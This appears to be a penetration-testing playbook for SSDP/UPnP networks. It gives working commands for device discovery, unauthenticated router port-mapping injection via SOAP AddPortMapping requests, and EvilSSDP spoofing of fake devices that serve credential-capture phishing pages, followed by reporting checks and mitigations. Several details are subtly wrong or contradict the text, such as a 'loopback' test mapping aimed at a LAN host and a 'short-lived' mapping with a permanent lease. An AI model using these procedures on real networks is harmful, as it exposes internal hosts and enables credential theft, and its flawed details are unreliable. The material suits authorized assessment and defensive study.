## SSDP / UPnP Service Discovery Reconnaissance

**When to use:** You need to know whether a LAN or remote segment exposes UPnP/IGD control planes, and which devices (routers, printers, NAS, IP cameras, media boxes) answer SSDP, before deciding whether to enumerate services, test NAT mappings, or spoof devices.

### 1. Baseline SSDP discovery (UDP/1900)

**Preconditions:** On the same L2/L3 broadcast domain as the target, or routable to it. UDP 1900 must be reachable (many enterprise networks filter it; home routers allow it).

1. Send an SSDP `M-SEARCH` for all root devices and capture `NOTIFY`/responses:

```bash
python3 - <<'PY'
from scapy.all import *
conf.verb = 1
msg = (
 'M-SEARCH * HTTP/1.1\r\n'
 'HOST: 239.255.255.250:1900\r\n'
 'MAN: "ssdp:discover"\r\n'
 'MX: 2\r\n'
 'ST: ssdp:all\r\n\r\n'
).encode()
sendto(msg, ('239.255.255.250', 1900))
sniff(iface=sys.argv[1] if len(sys.argv)>1 else 'eth0', timeout=6, prn=lambda p: p.show())
PY
```

2. Alternative, no raw sockets needed — nmap UDP service scripts (verify the script exists in your build with `ls /usr/share/nmap/scripts/ | grep -i upnp`):

```bash
nmap -sU -p 1900 --packet-trace --script upnp-info 192.168.1.0/24
```

3. Interpret results into an inventory table:

| Field | Meaning | Use it for |
|---|---|---|
| `Location:` header | URL of the device description XML | fetch description in step 4 |
| `USN:` / `ST:` | Device type, e.g. `urn:schemas-upnp-org:device:InternetGatewayDevice:1` | classify device and its role |
| `SERVER:` | Vendor/product string + version | fingerprint firmware, hunt known CVEs |
| `NT`/`NTS` | Notification subtype (`ssdp:alive`, `ssdp:byebye`) | map device churn over time |

### 2. UPnP description and control-plane enumeration

**When to use:** A device answered SSDP; you now need its service list, control URLs, and whether `WANIPConnection` (IGD) is exposed — this determines if NAT manipulation is possible.

**Preconditions:** The `Location:` URL from step 1 must be reachable from your host; SOAP POSTs to the control URL must be permitted outbound/inbound.

1. Pull the device description XML and extract service types, control URLs, and presentation URL:

```bash
curl -s http://192.168.1.1:5000/rootDesc.xml | tee rootDesc.xml
grep -oE '<serviceType>[^<]+|<controlURL>[^<]+|<eventSubURL>[^<]+|<presentationURL>[^<]+' rootDesc.xml
```

2. Enumerate all devices/services with Miranda (Python 3; install via `pip install -r requirements.txt` in the tool dir):

```bash
python3 miranda.py -d 192.168.1.1          # device + service listing
python3 miranda.py -t 192.168.1.1          # verbose: dump actions and args
python3 miranda.py -s 192.168.1.1          # subscribe to events
```

3. Enumerate action arguments and variable tables (this is where `AddPortMapping`/`GetExternalIPAddress` show up):

```bash
python3 miranda.py -a 192.168.1.1
python3 miranda.py -x 192.168.1.1
```

4. Bulk-discover a range using the upstream suite (miranda wrapper + upnp-arsenal helper scripts):

```bash
git clone https://github.com/jpacket/upnp-arsenal.git && cd upnp-arsenal
./upnp-discover 192.168.1.0/24
```

5. Record results per host in a table (host, vendor, IGD present, WANIPConnection version, auth required Y/N). Hosts with IGD + no auth are the highest-value findings.

## IGD Port-Mapping Abuse (WANIPConnection)

**When to use:** A router exposes `WANIPConnection`/`WANCommonInterfaceConfig` with unauthenticated SOAP control, letting you create inbound NAT mappings from the WAN side. Use only with written authorization — the operation changes router state and can expose internal hosts to the internet.

**Preconditions:** Explicit, signed authorization naming the target router and the mapping test; `curl` with SOAP 1.1 support; SOAP control URL obtained from step 2; client on the correct side of the NAT.

1. Confirm the IGD service and its control URL (`WANIPConnection:1`, `WANIPConnection:2`, or `WANCommonInterfaceConfig:1`).
2. Query the external address with a minimal SOAP envelope:

```bash
curl -s -X POST http://192.168.1.1:5000/control/WANIPnConnection \
  -H 'Content-Type: text/xml; charset="utf-8"' \
  -H 'SOAPAction: "urn:schemas-upnp-org:service:WANIPConnection:1#GetExternalIPAddress"' \
  --data '<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
 <s:Body>
  <u:GetExternalIPAddress xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1"></u:GetExternalIPAddress>
 </s:Body>
</s:Envelope>'
```

3. List existing mappings:

```bash
curl -s -X POST http://192.168.1.1:5000/control/WANIPnConnection \
  -H 'Content-Type: text/xml; charset="utf-8"' \
  -H 'SOAPAction: "urn:schemas-upnp-org:service:WANIPConnection:1#GetGenericPortMappingEntry"' \
  --data '<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
 <s:Body>
  <u:GetGenericPortMappingEntry xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1">
   <u:NewPortMappingIndex>0</u:NewPortMappingIndex>
  </u:GetGenericPortMappingEntry>
 </s:Body>
</s:Envelope>'
```

4. Create a benign test mapping (high external port, loopback target, short-lived, own listener) to prove write access:

```bash
curl -s -X POST http://192.168.1.1:5000/control/WANIPnConnection \
  -H 'Content-Type: text/xml; charset="utf-8"' \
  -H 'SOAPAction: "urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping"' \
  --data '<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
 <s:Body>
  <u:AddPortMapping xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1">
   <u:NewRemoteHost></u:NewRemoteHost>
   <u:NewExternalPort>50000</u:NewExternalPort>
   <u:NewInternalPort>80</u:NewInternalPort>
   <u:NewProtocol>TCP</u:NewProtocol>
   <u:NewInternalClient>192.168.1.10</u:NewInternalClient>
   <u:NewEnabled>1</u:NewEnabled>
   <u:NewPortMappingDescription>audit-test</u:NewPortMappingDescription>
   <u:NewLeaseDuration>0</u:NewLeaseDuration>
  </u:AddPortMapping>
 </s:Body>
</s:Envelope>'
```

5. Remove the mapping after verification (do not leave router state altered):

```bash
curl -s -X POST http://192.168.1.1:5000/control/WANIPnConnection \
  -H 'Content-Type: text/xml; charset="utf-8"' \
  -H 'SOAPAction: "urn:schemas-upnp-org:service:WANIPConnection:1#DeletePortMapping"' \
  --data '<?xml version="1.0"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
 <s:Body>
  <u:DeletePortMapping xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1">
   <u:NewRemoteHost></u:NewRemoteHost>
   <u:NewExternalPort>50000</u:NewExternalPort>
  </u:DeletePortMapping>
 </s:Body>
</s:Envelope>'
```

6. Automate the sweep with the upnp-arsenal mapping tester (authorized environments only; it attempts mappings across discovered IGDs):

```bash
git clone https://github.com/jpacket/upnp-arsenal.git && cd upnp-arsenal/umap
python3 umap.py -a 192.168.1.1
```

7. Verify reachability of the injected mapping from an external vantage point (attacker-controlled host outside the NAT), then delete it again.

| Result | Interpretation | Report as |
|---|---|---|
| `AddPortMapping` returns 200 | IGD control is writable | Unauthenticated NAT traversal / port injection (critical) |
| `500 Internal Error` with `401 Unauthorized` | SOAP control requires auth | Weak-authentication test on IGD credentials |
| `714 ActionNotFound` | Device is not an IGD or version differs | Non-IGD UPnP device; pivot to other services |
| No `WANIPConnection` service | No NAT abuse path | Report discovery exposure only |

## UPnP Device Spoofing with EvilSSDP

**When to use:** An authorized social-engineering / deception assessment: you need to prove that a network segment trusts SSDP announcements, so an attacker on the LAN can inject a fake device (appearing in Windows Explorer / UPnP device lists) that serves a phishing page or credential-capture form.

**Preconditions:** (a) Written authorization covering deception/credential-capture testing and the exact templates used; (b) Attacker host on the same broadcast domain as the victims — SSDP multicast `239.255.255.250:1900` does not cross routed boundaries by default; (c) Ability to send raw UDP/1900 and host a local HTTP server; (d) A capture endpoint and a test account — never point templates at production credential stores; (e) Confirm the exact flag set of the build in use with `--help`, as CLI options differ across releases.

1. Enumerate the target segment first (steps in section 1) and record which real devices own the vendor strings you intend to imitate — spoofing an absent brand is a weak test.
2. Prepare the deception content:
   - A static HTML landing page served over HTTP.
   - A form template whose `action` POSTs to your collector endpoint.
   - Optional post-capture redirect (`-u`) so the victim lands on a plausible page and the deception is not broken by an error.
3. Serve the template locally and confirm it renders and that the POST lands where intended:

```bash
python3 -m http.server 8000 --bind 0.0.0.0
curl -s -X POST http://127.0.0.1:8000/collect -d 'user=test&pass=test' -o /dev/null -w '%{http_code}\n'
```

4. Launch the spoofing tool on the attacker interface, pointing at the template and collector:

```bash
./Evil-SSDP --interface eth0 --template template.html --url http://192.168.1.50:8000/
```

5. Verify the spoof is live before letting victims interact — from a third host on the segment:

```bash
python3 - <<'PY'
from scapy.all import *
msg = ('M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n'
       'MAN: "ssdp:discover"\r\nMX: 2\r\nST: ssdp:all\r\n\r\n').encode()
sendto(msg, ('239.255.255.250', 1900))
sniff(iface='eth0', timeout=6, prn=lambda p: p.show())
PY
```

6. Confirm the device appears in the OS device browser on the victim host (Windows Explorer "Network" / "Devices and Printers", or `dnscmd`/Network view in Linux desktops) and that the presented name and icon match a trusted vendor.
7. Run the exercise in short, scheduled windows; log every capture with the timestamp and template name for the client report, then destroy captured credentials immediately after reporting.

| Template class | Presented as | What the test proves |
|---|---|---|
| Scanner | Scanner/printer device prompting a driver install | Blind binary installation path / unsigned driver trust |
| Office365 | Cloud productivity service sign-in | Brand impersonation and credential-entry over plain HTTP |
| Password vault | Local password manager vault | Credential-capture viability and lack of TLS enforcement |

### SSDP response injection (manual alternative)

**When to use:** The tool cannot run on your host, or you need precise control over the announced fields to test a specific client's parsing behavior.

**Preconditions:** Root on the host or `CAP_NET_RAW`; you can bind UDP/1900 and join the multicast group `239.255.255.250`.

1. Craft the `NOTIFY`/response payload with the desired `USN`, `Location`, and `SERVER`:

```bash
cat > ssdp_notify.bin <<'EOF'
NOTIFY * HTTP/1.1
HOST: 239.255.255.250:1900
CACHE-CONTROL: max-age=1800
LOCATION: http://192.168.1.50:8000/desc.xml
NT: urn:schemas-upnp-org:device:InternetGatewayDevice:1
NTS: ssdp:alive
SERVER: Linux/3.12 UPnP/1.0 MiniUPnPd/1.4
USN: uuid:11111111-2222-3333-4444-555555555555::urn:schemas-upnp-org:device:InternetGatewayDevice:1

EOF
```

2. Announce repeatedly (devices that are polled or that re-parse the device list will drop a single packet):

```bash
while true; do
  socat -u UDP-RECV:0 /dev/null >/dev/null 2>&1
  python3 -c "
import socket
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM,socket.IPPROTO_UDP)
s.setsockopt(socket.IPPROTO_IP,socket.IP_MULTICAST_TTL,2)
s.sendto(open('ssdp_notify.bin','rb').read(),('239.255.255.250',1900))
" 
  sleep 5
done
```

3. Serve a matching description document so the client can fetch it without error:

```bash
cat > desc.xml <<'EOF'
<?xml version="1.0"?>
<root xmlns="urn:schemas-upnp-org:device-1-0">
 <specVersion><major>1</major><minor>0</minor></specVersion>
 <device>
  <deviceType>urn:schemas-upnp-org:device:InternetGatewayDevice:1</deviceType>
  <friendlyName>Fake Gateway</friendlyName>
  <manufacturer>ACME</manufacturer>
  <modelName>Router</modelName>
  <UDN>uuid:11111111-2222-3333-4444-555555555555</UDN>
  <serviceList>
   <service>
    <serviceType>urn:schemas-upnp-org:service:WANIPConnection:1</serviceType>
    <serviceId>urn:upnp-org:serviceId:WANIPConn1</serviceId>
    <controlURL>/control/WANIPnConnection</controlURL>
    <eventSubURL>/event/WANIPnConnection</eventSubURL>
    <SCPDURL>/WANCfg.xml</SCPDURL>
   </service>
  </serviceList>
 </device>
</root>
EOF
python3 -m http.server 8000 --bind 0.0.0.0
```

4. Teardown: kill the announcement loop, remove `ssdp_notify.bin`/`desc.xml`, and confirm no residual entries remain in victim device lists.

## Assessment Checks and Reporting

**When to use:** Before reporting, you need reproducible evidence that the segment accepted unauthenticated SSDP and UPnP control.

| Check | Command / test | Pass condition for the client |
|---|---|---|
| SSDP multicast reachable | Section 1 steps 1–2 | Client should block or authenticate SSDP on sensitive segments |
| Device spoofing succeeded | Section "UPnP Device Spoofing", step 6 | Client should not render unknown UPnP devices as trusted |
| IGD control writable | Section 2, steps 2–4 | Client should require authenticated SOAP control |
| Mapping cleanup | Section 2, step 5 returns 200 and `GetGenericPortMappingEntry` shows no test entry | Router state restored |

1. Capture packet-level evidence (full `M-SEARCH`/`NOTIFY` exchange plus one SOAP request/response) for the report.
2. Record client-side impact separately from technical impact: an SSDP spoof that renders in Explorer is a trust-boundary failure even with zero captured credentials.
3. Confirm every test artifact (templates, collector endpoints, mappings, spoofed announcements) is torn down and re-verified with a follow-up discovery run.

## Mitigations to Recommend

**When to use:** Every engagement that touches SSDP/UPnP should end with actionable client-side remediation.

| Mitigation | Where it applies | Verification |
|---|---|---|
| Disable UPnP / IGD on gateway and end devices | Home routers, NAS, printers, cameras | Re-run section 1; device no longer answers `ssdp:all` |
| Filter SSDP (UDP 1900) and multicast across routed boundaries | Enterprise VLANs, guest and IoT segments | `tcpdump -i <iface> 'udp port 1900'` shows no forwarded announcements |
| Require authentication for SOAP control on IGD | Router management interface | `AddPortMapping` returns `401 Unauthorized` without credentials |
| Apply egress filtering so internal hosts cannot join `239.255.255.250` | Core switch / ACL | Announcement attempts from a host are dropped |
| Monitor for SSDP/UPnP traffic and alert on volume or new `USN` values | SIEM rules | Test spoof traffic raises an alert |
| Enforce HTTPS and block HTTP credential forms; user education on UPnP-based phishing | Endpoint + awareness | Phishing test results improve after training |
